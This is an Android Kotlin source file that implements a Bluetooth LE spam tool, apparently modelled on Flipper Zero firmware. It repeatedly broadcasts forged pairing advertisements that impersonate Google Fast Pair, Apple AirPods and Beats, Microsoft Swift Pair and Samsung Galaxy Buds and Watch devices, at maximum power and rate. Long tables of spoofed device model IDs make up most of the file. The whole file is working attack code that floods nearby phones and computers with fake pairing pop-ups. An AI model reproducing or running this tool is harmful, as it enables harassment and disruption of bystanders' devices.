package com.rocketgod.mayhem.core

import android.Manifest
import android.annotation.SuppressLint
import android.bluetooth.BluetoothAdapter
import android.bluetooth.BluetoothManager
import android.bluetooth.le.AdvertiseData
import android.bluetooth.le.AdvertisingSet
import android.bluetooth.le.AdvertisingSetCallback
import android.bluetooth.le.AdvertisingSetParameters
import android.bluetooth.le.BluetoothLeAdvertiser
import android.content.Context
import android.content.pm.PackageManager
import android.os.Build
import android.os.ParcelUuid
import androidx.core.content.ContextCompat
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.Job
import kotlinx.coroutines.SupervisorJob
import kotlinx.coroutines.delay
import kotlinx.coroutines.flow.MutableStateFlow
import kotlinx.coroutines.flow.StateFlow
import kotlinx.coroutines.isActive
import kotlinx.coroutines.launch
import java.util.UUID
import kotlin.random.Random

object BleSpam {

    enum class Target { ANDROID, APPLE, WINDOWS, SAMSUNG, ALL }

    private val scope = CoroutineScope(SupervisorJob() + Dispatchers.Default)
    private var job: Job? = null
    private var advertiser: BluetoothLeAdvertiser? = null

    private val _running = MutableStateFlow(false)
    val running: StateFlow<Boolean> = _running

    private val _sent = MutableStateFlow(0)
    val sent: StateFlow<Int> = _sent

    private val _lastDevice = MutableStateFlow("")
    val lastDevice: StateFlow<String> = _lastDevice

    private val _lastError = MutableStateFlow(0)
    val lastError: StateFlow<Int> = _lastError

    private val callback = object : AdvertisingSetCallback() {
        override fun onAdvertisingSetStarted(set: AdvertisingSet?, txPower: Int, status: Int) {
            if (status == AdvertisingSetCallback.ADVERTISE_SUCCESS) _sent.value++ else _lastError.value = status
        }
    }

    fun needsPermission(ctx: Context): Boolean =
        Build.VERSION.SDK_INT >= Build.VERSION_CODES.S &&
            ContextCompat.checkSelfPermission(ctx, Manifest.permission.BLUETOOTH_ADVERTISE) != PackageManager.PERMISSION_GRANTED

    @SuppressLint("MissingPermission")
    fun start(ctx: Context, target: Target, intervalMs: Long = 100L) {
        if (_running.value) return
        if (needsPermission(ctx)) return
        val mgr = ctx.getSystemService(Context.BLUETOOTH_SERVICE) as? BluetoothManager ?: return
        val adapter = mgr.adapter ?: return
        val adv = adapter.bluetoothLeAdvertiser ?: return
        advertiser = adv
        _running.value = true
        _sent.value = 0
        _lastDevice.value = ""

        job = scope.launch {
            while (isActive && _running.value) {
                try { adv.stopAdvertisingSet(callback) } catch (_: Exception) {}
                val (data, name) = nextPayload(target)
                try {
                    adv.startAdvertisingSet(advParams(), data, null, null, null, callback)
                    _lastDevice.value = name
                } catch (_: Exception) {}
                delay(intervalMs)
            }
        }
    }

    @SuppressLint("MissingPermission")
    fun stop() {
        _running.value = false
        job?.cancel()
        job = null
        try { advertiser?.stopAdvertisingSet(callback) } catch (_: Exception) {}
        advertiser = null
    }

    // True ADV_NONCONN_IND: non-connectable AND non-scannable, exactly matching the Flipper's extra_beacon
    // (aci_gap_additional_beacon_start). The simple startAdvertising API always makes a non-connectable advert
    // scannable (ADV_SCAN_IND), which is a different PDU type from the Flipper; the extended API with
    // setScannable(false) is the only way to emit a pure non-connectable beacon. Non-connectable means no
    // Flags field is added, so the full 31-byte Apple payload fits. Fastest interval, highest TX power.
    private fun advParams(): AdvertisingSetParameters =
        AdvertisingSetParameters.Builder()
            .setLegacyMode(true)
            .setConnectable(false)
            .setScannable(false)
            .setInterval(AdvertisingSetParameters.INTERVAL_MIN)
            .setTxPowerLevel(AdvertisingSetParameters.TX_POWER_HIGH)
            .build()

    private fun nextPayload(target: Target): Pair<AdvertiseData, String> = when (target) {
        Target.ANDROID  -> fastPairPayload()
        Target.APPLE    -> continuityPayload()
        Target.WINDOWS  -> swiftPairPayload()
        Target.SAMSUNG  -> samsungPayload()
        Target.ALL      -> when (Random.nextInt(4)) {
            0 -> fastPairPayload()
            1 -> continuityPayload()
            2 -> swiftPairPayload()
            else -> samsungPayload()
        }
    }

    // Manufacturer-specific advertise data, built without the device name or TX power level.
    private fun mfgAd(manufacturerId: Int, payload: ByteArray): AdvertiseData {
        val b = AdvertiseData.Builder()
        b.setIncludeDeviceName(false)
        b.setIncludeTxPowerLevel(false)
        b.addManufacturerData(manufacturerId, payload)
        return b.build()
    }

    // --- Google Fast Pair: service data under UUID 0xFE2C, 3-byte model ID ---

    private val fastPairUuid = ParcelUuid(UUID.fromString("0000fe2c-0000-1000-8000-00805f9b34fb"))

    private fun fastPairPayload(): Pair<AdvertiseData, String> {
        val entry = FAST_PAIR_DEVICES.entries.random()
        val modelBytes = hexDecode(entry.key)
        val data = AdvertiseData.Builder()
            .setIncludeDeviceName(false)
            .setIncludeTxPowerLevel(true)
            .addServiceData(fastPairUuid, modelBytes)
            .build()
        return data to entry.value
    }

    // --- Apple Continuity (ProximityPair type 0x07): manufacturer data under ID 76 ---

    private fun continuityPayload(): Pair<AdvertiseData, String> {
        val entry = APPLE_DEVICES.entries.random()
        val deviceCode = hexDecode(entry.key)
        val payload = ByteArray(27)
        payload[0] = 0x07                                         // continuity type
        payload[1] = 0x19                                         // payload size (25)
        payload[2] = 0x01                                         // prefix (Momentum-verified)
        payload[3] = deviceCode[0]                                // device code high
        payload[4] = deviceCode[1]                                // device code low
        payload[5] = 0x55                                         // status (Momentum-verified)
        payload[6] = ((Random.nextInt(10) shl 4) or Random.nextInt(10)).toByte()  // buds battery
        payload[7] = ((Random.nextInt(8) shl 4) or Random.nextInt(10)).toByte()   // case battery
        payload[8] = Random.nextInt(256).toByte()                 // lid counter
        payload[9] = 0x00                                         // color
        payload[10] = 0x00
        Random.nextBytes(payload, 11, 27)                         // 16 random bytes

        return mfgAd(76, payload) to entry.value                  // 0x004C = Apple
    }

    // --- Microsoft Swift Pair: manufacturer data under ID 6, prefix 03 00 80 + name ---

    private fun swiftPairPayload(): Pair<AdvertiseData, String> {
        val name = SWIFT_PAIR_NAMES.random()
        val prefix = byteArrayOf(0x03, 0x00, 0x80.toByte())
        val payload = prefix + name.toByteArray(Charsets.US_ASCII)
        return mfgAd(6, payload) to name                          // 0x0006 = Microsoft
    }

    // --- Samsung Easy Setup: manufacturer data under ID 117 ---

    private fun samsungPayload(): Pair<AdvertiseData, String> {
        return if (Random.nextBoolean()) samsungBudsPayload() else samsungWatchPayload()
    }

    private fun samsungBudsPayload(): Pair<AdvertiseData, String> {
        val entry = SAMSUNG_BUDS.entries.random()
        val idHex = entry.key
        val idBytes = hexDecode(idHex.substring(0, 4) + "01" + idHex.substring(4))
        val prepend = hexDecode("42098102141503210109")
        val append  = hexDecode("063C948E00000000C700")
        val payload = prepend + idBytes + append
        return mfgAd(117, payload) to entry.value                 // 0x0075 = Samsung
    }

    private fun samsungWatchPayload(): Pair<AdvertiseData, String> {
        val entry = SAMSUNG_WATCHES.entries.random()
        val prepend = hexDecode("010002000101FF000043")
        val idByte = hexDecode(entry.key)
        val payload = prepend + idByte
        return mfgAd(117, payload) to entry.value
    }

    private fun hexDecode(hex: String): ByteArray {
        val clean = hex.replace(" ", "")
        return ByteArray(clean.length / 2) { i ->
            ((Character.digit(clean[i * 2], 16) shl 4) + Character.digit(clean[i * 2 + 1], 16)).toByte()
        }
    }

    // ---- Device databases ----

    private val FAST_PAIR_DEVICES = mapOf(
        "9ADB11" to "Pixel Buds Pro",
        "A7D7A0" to "Pixel Buds Pro",
        "F2020E" to "Pixel Buds Pro",
        "F58DE7" to "Pixel Buds Pro",
        "1CC144" to "Pixel Buds",
        "641C2C" to "Pixel Buds",
        "87BD86" to "Pixel Buds",
        "96FEB2" to "Pixel Buds",
        "AD0FAB" to "Pixel Buds",
        "D46C23" to "Pixel Buds",
        "DA2DB1" to "Pixel Buds Pro 2",
        "FB19ED" to "Pixel Buds Pro 2",
        "C193F7" to "Pixel Buds Pro 2",
        "C55C79" to "Pixel Buds Pro 2",
        "21CE29" to "Google Pixel Watch",
        "28EF82" to "Google Pixel Watch",
        "637582" to "Google Pixel Watch",
        "4D1789" to "Google Pixel Watch",
        "6ED784" to "Google Pixel Watch",
        "7DE285" to "Google Pixel Watch",
        "90613C" to "Google Pixel Watch",
        "BAA5F2" to "Google Pixel Watch",
        "38B14F" to "Google Pixel Watch 2",
        "558C12" to "Google Pixel Watch 2",
        "56D370" to "Google Pixel Watch 2",
        "7DEDF3" to "Google Pixel Watch 2",
        "AD4581" to "Google Pixel Watch 2",
        "CBCB44" to "Google Pixel Watch 2",
        "CC4FD6" to "Google Pixel Watch 2",
        "1E76CE" to "Pixel Watch 3",
        "2C99ED" to "Pixel Watch 3",
        "4D4FA4" to "Pixel Watch 3",
        "695D58" to "Pixel Watch 3",
        "6BDB2D" to "Pixel Watch 3",
        "252A97" to "Pixel Watch 4",
        "455E34" to "Pixel Watch 4",
        "651110" to "Pixel Watch 4",
        "8F2137" to "Pixel Watch 4",
        "6FEBFF" to "Pixel Watch 4",
        "2EA117" to "Jabra Elite 10",
        "5A19AE" to "Jabra Elite 10",
        "A377E8" to "Jabra Elite 10",
        "DAD3A6" to "Jabra Elite 10",
        "23E944" to "Jabra Elite 5",
        "ABE3F2" to "Jabra Elite 5",
        "2CC1D3" to "Jabra Elite 4",
        "B34F93" to "Jabra Elite 4",
        "39A8BA" to "Jabra Elite 8 Active",
        "3DE13B" to "Jabra Elite 8 Active",
        "AE8DCA" to "Jabra Elite 8 Active",
        "78C6EC" to "Jabra Elite 2",
        "EABD5E" to "Jabra Elite 3",
        "2BE547" to "Bose NC 700 Headphones",
        "AD194F" to "Bose QC Ultra Earbuds",
        "E19581" to "Bose QC Ultra Headphones",
        "6D468C" to "Bose Ultra Open Earbuds",
        "705DAD" to "Bose Ultra Open Earbuds",
        "85AB26" to "Bose Ultra Open Earbuds",
        "8C62B8" to "Bose Ultra Open Earbuds",
        "9471A0" to "Bose Ultra Open Earbuds",
        "9B5E19" to "Bose Ultra Open Earbuds",
        "9D34C8" to "Bose Ultra Open Earbuds",
        "ACBA98" to "Bose Ultra Open Earbuds",
        "BCB20B" to "Bose Ultra Open Earbuds",
        "803861" to "WH-1000XM5",
        "6F40BE" to "WH-1000XM5",
        "AAD97E" to "WH-1000XM5",
        "C4837A" to "WH-1000XM5",
        "ED2964" to "WH-1000XM5",
        "635B86" to "WH-1000XM4",
        "6E0A3E" to "WH-1000XM4",
        "8F0679" to "WH-1000XM4",
        "BA2B3D" to "WH-1000XM4",
        "F1E726" to "WH-1000XM4",
        "F3622C" to "WH-1000XM4",
        "5A2B4A" to "WF-1000XM4",
        "CF8E40" to "WF-1000XM4",
        "676036" to "WF-1000XM5",
        "9AE05C" to "WF-1000XM5",
        "BEBAAA" to "WF-1000XM5",
        "F823ED" to "WF-1000XM5",
        "2AB3EF" to "WH-1000XM6",
        "3DD340" to "WH-1000XM6",
        "610D7B" to "WH-1000XM6",
        "62F690" to "WH-1000XM6",
        "70347B" to "WH-1000XM6",
        "98CFD8" to "WH-1000XM6",
        "CC2859" to "WH-1000XM6",
        "DDCAE5" to "WH-1000XM6",
        "D87C41" to "WH-1000XM6",
        "1C4758" to "Beats Studio Buds +",
        "2F4F0A" to "Beats Solo 4",
        "6A83E4" to "Beats Solo Buds",
        "A1C671" to "Beats Studio Pro",
        "4CF8E0" to "Beats Pill",
        "4853B6" to "Set up your new Pixel 4",
        "486DDB" to "Set up your new Pixel 4a",
        "611F26" to "Set up your new Pixel 5",
        "399F82" to "Set up your new Pixel XL",
        "77C7D7" to "Set up your new Pixel 3",
        "85C655" to "Set up your new Pixel 3a",
        "90093A" to "Set up your new Pixel 3a XL",
        "7DF6A4" to "Set up your new Pixel 2 XL",
        "4D8A1B" to "Set up your new Pixel",
        "D56698" to "Set up your device",
        "D362FE" to "Pixel 8",
        "2E4822" to "Quest 3",
        "F14411" to "Quest 3S",
        "306846" to "Chromebook",
        "E9316C" to "Chromebase",
        "302F3C" to "Nest Hub",
        "CF3B5A" to "Nest Hub (2nd Gen)",
        "389936" to "Galaxy S23",
        "4A04FE" to "Galaxy S23+",
        "48C438" to "Galaxy S22",
        "7DFE61" to "Galaxy S22+",
        "7C1A08" to "Galaxy S20 Ultra 5G",
        "7785C4" to "Galaxy S20+ 5G",
        "342200" to "Kia",
        "38E101" to "Your BMW",
        "82F492" to "Hyundai",
        "BAF2BF" to "Hyundai",
        "94C33F" to "Mustang",
        "BA33FA" to "VW",
        "A382C3" to "Bronco",
        "472C17" to "Ford Digital Experience",
        "349228" to "Surface Earbuds",
        "31D53D" to "Nothing ear (1)",
        "624011" to "Nothing ear (1)",
        "2D6FDA" to "Nothing Headphone (1)",
        "C19ECD" to "Nothing Headphone (1)",
        "5E3FBC" to "Nothing Ear (a)",
        "839E9A" to "Nothing Ear (a)",
        "8B6380" to "Nothing Ear (a)",
        "C34F3B" to "Nothing Ear (a)",
        "A20444" to "Nothing Ear",
        "FEB1C7" to "Nothing Ear",
        "ACC520" to "Ear (2)",
        "CC3444" to "Nothing Ear (open)",
        "FC3AAF" to "Nothing Ear (open)",
        "3390EA" to "moto tag",
        "B4122F" to "moto tag",
        "225243" to "moto buds",
        "3E4192" to "moto buds",
        "B2860C" to "moto buds",
        "E7B6BC" to "moto buds",
        "3F7847" to "moto buds+",
        "8F7B0A" to "moto buds+",
        "347166" to "OnePlus Buds Z2",
        "42794B" to "OnePlus Buds Z2",
        "4A7C23" to "OnePlus Buds Pro 3",
        "6F98BB" to "OnePlus Buds Pro 3",
        "927BA1" to "OnePlus Buds Pro 3",
        "347C9F" to "OnePlus Buds 3",
        "7EA496" to "OnePlus Buds 3",
        "A7E966" to "OnePlus Buds 3",
        "F33254" to "OnePlus Buds 3",
        "5433C8" to "OnePlus Watch 2",
        "81422B" to "OnePlus Watch 2",
        "34C9EA" to "OnePlus Watch 3",
        "A7F759" to "OnePlus Watch 3",
        "54ABBD" to "Redmi Buds 5",
        "56ED19" to "Redmi Buds 5",
        "9F33D5" to "Redmi Buds 5",
        "A3B280" to "Redmi Buds 5",
        "E922EB" to "Redmi Buds 5",
        "33EB40" to "Redmi Buds 6",
        "92BCEB" to "Redmi Buds 6",
        "C336A1" to "Redmi Buds 6",
        "352EE9" to "Xiaomi Watch 2",
        "BDA989" to "Xiaomi Watch 2",
        "CDFA4D" to "Xiaomi Watch 2",
        "730D44" to "Xiaomi Buds 4 Pro",
        "94A9A3" to "Xiaomi Buds 5",
        "37660C" to "MiTag",
        "BBE0D0" to "MiTag",
        "290F12" to "OPPO Enco X2",
        "B2A358" to "OPPO Enco X2",
        "5737EB" to "OPPO Watch X",
        "C86454" to "OPPO Watch X",
        "528C42" to "soundcore Liberty 4 NC",
        "CE9C29" to "soundcore Liberty 4 NC",
        "725317" to "soundcore Liberty 4 Pro",
        "8A9C22" to "soundcore Liberty 4 Pro",
        "F71385" to "soundcore Liberty 4 Pro",
        "96A5F3" to "soundcore Motion X600",
        "970D36" to "soundcore Motion X600",
        "9F4720" to "soundcore Motion X600",
        "EBCFE1" to "soundcore Motion X600",
        "09CEEF" to "JBL Flip 6",
        "3C0E94" to "JBL Flip 6",
        "6F116A" to "JBL Flip 6",
        "92BDAD" to "JBL Flip 6",
        "AA0A7D" to "JBL Flip 6",
        "AB61D5" to "JBL Flip 6",
        "F1128C" to "JBL Flip 6",
        "4B0A86" to "JBL Flip 7",
        "5D1200" to "JBL Flip 7",
        "71A9D4" to "JBL Flip 7",
        "8E6260" to "JBL Flip 7",
        "AE620F" to "JBL Flip 7",
        "9F993E" to "JBL Boombox 3",
        "F43E93" to "JBL Boombox 3",
        "4D2EC7" to "JBL Boombox 4",
        "85CBAC" to "JBL Boombox 4",
        "A380A7" to "JBL Boombox 4",
        "A8E664" to "JBL Boombox 4",
        "47E164" to "JBL Tour Pro 3",
        "B94426" to "JBL Tour Pro 3",
        "BC9193" to "JBL Tour Pro 3",
        "4C5DB7" to "JBL Charge 6",
        "742E52" to "JBL Charge 6",
        "814C5F" to "JBL Charge 6",
        "82C643" to "JBL Charge 6",
        "867568" to "JBL Charge 6",
        "8FE661" to "JBL Charge 6",
        "A11718" to "JBL Charge 6",
        "A26B89" to "JBL Charge 6",
        "B1BB91" to "JBL Charge 6",
        "B85FBC" to "JBL Charge 6",
        "BC9091" to "JBL Charge 6",
        "E7C26C" to "JBL Xtreme 4",
        "ADF336" to "JBL Xtreme 4",
        "D45F03" to "JBL Xtreme 4",
        "87B926" to "Technics EAH-AZ80",
        "331C32" to "EAH-AZ60",
        "3F0B45" to "Technics EAH-AZ100",
        "890EAD" to "Technics EAH-AZ100",
        "F30A76" to "Technics EAH-AZ100",
        "E40E2D" to "TicWatch Pro 5",
        "3D558B" to "TicWatch Pro 5 Enduro",
        "5F8B09" to "TicWatch Pro 5 Enduro",
        "23DC9B" to "Fitbit Versa 2",
        "58EEB2" to "Fitbit Sense",
        "6D3D3E" to "Fitbit Sense 2",
        "BB98C8" to "Fitbit Versa 4",
        "3BC95C" to "Sony WF-1000XM3",
        "84978F" to "Chipolo LOOP",
        "B36B82" to "Chipolo LOOP",
        "D815F2" to "Chipolo LOOP",
        "E9D4E4" to "Chipolo LOOP",
        "1FC93B" to "Chipolo LOOP",
        "5E4A46" to "Chipolo POP",
        "74BEB9" to "Chipolo POP",
        "A05281" to "Chipolo POP",
        "D68353" to "Chipolo POP",
        "F31E34" to "Chipolo POP",
        "ED7E00" to "Chipolo CARD",
        "F376F1" to "Chipolo CARD Point",
        "6EDDA5" to "Chipolo ONE Point",
        "7A80ED" to "Glass Enterprise Edition 2",
        "212FF0" to "Pebblebee Tag",
        "A8C1E1" to "Pebblebee Clip",
    )

    private val APPLE_DEVICES = mapOf(
        "0E20" to "AirPods Pro",
        "0A20" to "AirPods Max",
        "0220" to "AirPods",
        "0F20" to "AirPods 2nd Gen",
        "1320" to "AirPods 3rd Gen",
        "1420" to "AirPods Pro 2nd Gen",
        "1020" to "Beats Flex",
        "0620" to "Beats Solo 3",
        "0320" to "Powerbeats 3",
        "0B20" to "Powerbeats Pro",
        "0C20" to "Beats Solo Pro",
        "1120" to "Beats Studio Buds",
        "0520" to "Beats X",
        "0920" to "Beats Studio 3",
        "1720" to "Beats Studio Pro",
        "1220" to "Beats Fit Pro",
        "1620" to "Beats Studio Buds+",
    )

    private val SWIFT_PAIR_NAMES = listOf(
        "JBL Flip 6",
        "Sony WH-1000XM5",
        "Bose QC Ultra",
        "AirPods Pro",
        "Surface Earbuds",
        "Xbox Controller",
        "Logitech MX Master",
        "Samsung Galaxy Buds",
        "Beats Studio Pro",
        "Jabra Elite 10",
        "Pixel Buds Pro",
        "Nothing ear (2)",
        "Marshall Major V",
        "Razer Hammerhead",
        "Skullcandy Crusher",
    )

    private val SAMSUNG_BUDS = mapOf(
        "EE7A0C" to "Fallback Buds",
        "9D1700" to "Fallback Dots",
        "39EA48" to "Light Purple Buds2",
        "A7C62C" to "Bluish Silver Buds2",
        "850116" to "Black Buds Live",
        "3D8F41" to "Gray & Black Buds2",
        "3B6D02" to "Bluish Chrome Buds2",
        "AE063C" to "Gray Beige Buds2",
        "B8B905" to "Pure White Buds",
        "EAAA17" to "Pure White Buds2",
        "D30704" to "Black Buds",
        "9DB006" to "French Flag Buds",
        "101F1A" to "Dark Purple Buds Live",
        "859608" to "Dark Blue Buds",
        "8E4503" to "Pink Buds",
        "2C6740" to "White & Black Buds2",
        "3F6718" to "Bronze Buds Live",
        "42C519" to "Red Buds Live",
        "AE073A" to "Black & White Buds2",
        "011716" to "Sleek Black Buds2",
    )

    private val SAMSUNG_WATCHES = mapOf(
        "1A" to "Fallback Watch",
        "01" to "White Watch4 Classic 44m",
        "02" to "Black Watch4 Classic 40m",
        "03" to "White Watch4 Classic 40m",
        "04" to "Black Watch4 44mm",
        "05" to "Silver Watch4 44mm",
        "06" to "Green Watch4 44mm",
        "07" to "Black Watch4 40mm",
        "08" to "White Watch4 40mm",
        "09" to "Gold Watch4 40mm",
        "0A" to "French Watch4",
        "0B" to "French Watch4 Classic",
        "0C" to "Fox Watch5 44mm",
        "11" to "Black Watch5 44mm",
        "12" to "Sapphire Watch5 44mm",
        "13" to "Purpleish Watch5 40mm",
        "14" to "Gold Watch5 40mm",
        "15" to "Black Watch5 Pro 45mm",
        "16" to "Gray Watch5 Pro 45mm",
        "17" to "White Watch5 44mm",
        "18" to "White & Black Watch5",
        "1B" to "Black Watch6 Pink 40mm",
        "1C" to "Gold Watch6 Gold 40mm",
        "1D" to "Silver Watch6 Cyan 44mm",
        "1E" to "Black Watch6 Classic 43m",
        "20" to "Green Watch6 Classic 43m",
    )
}
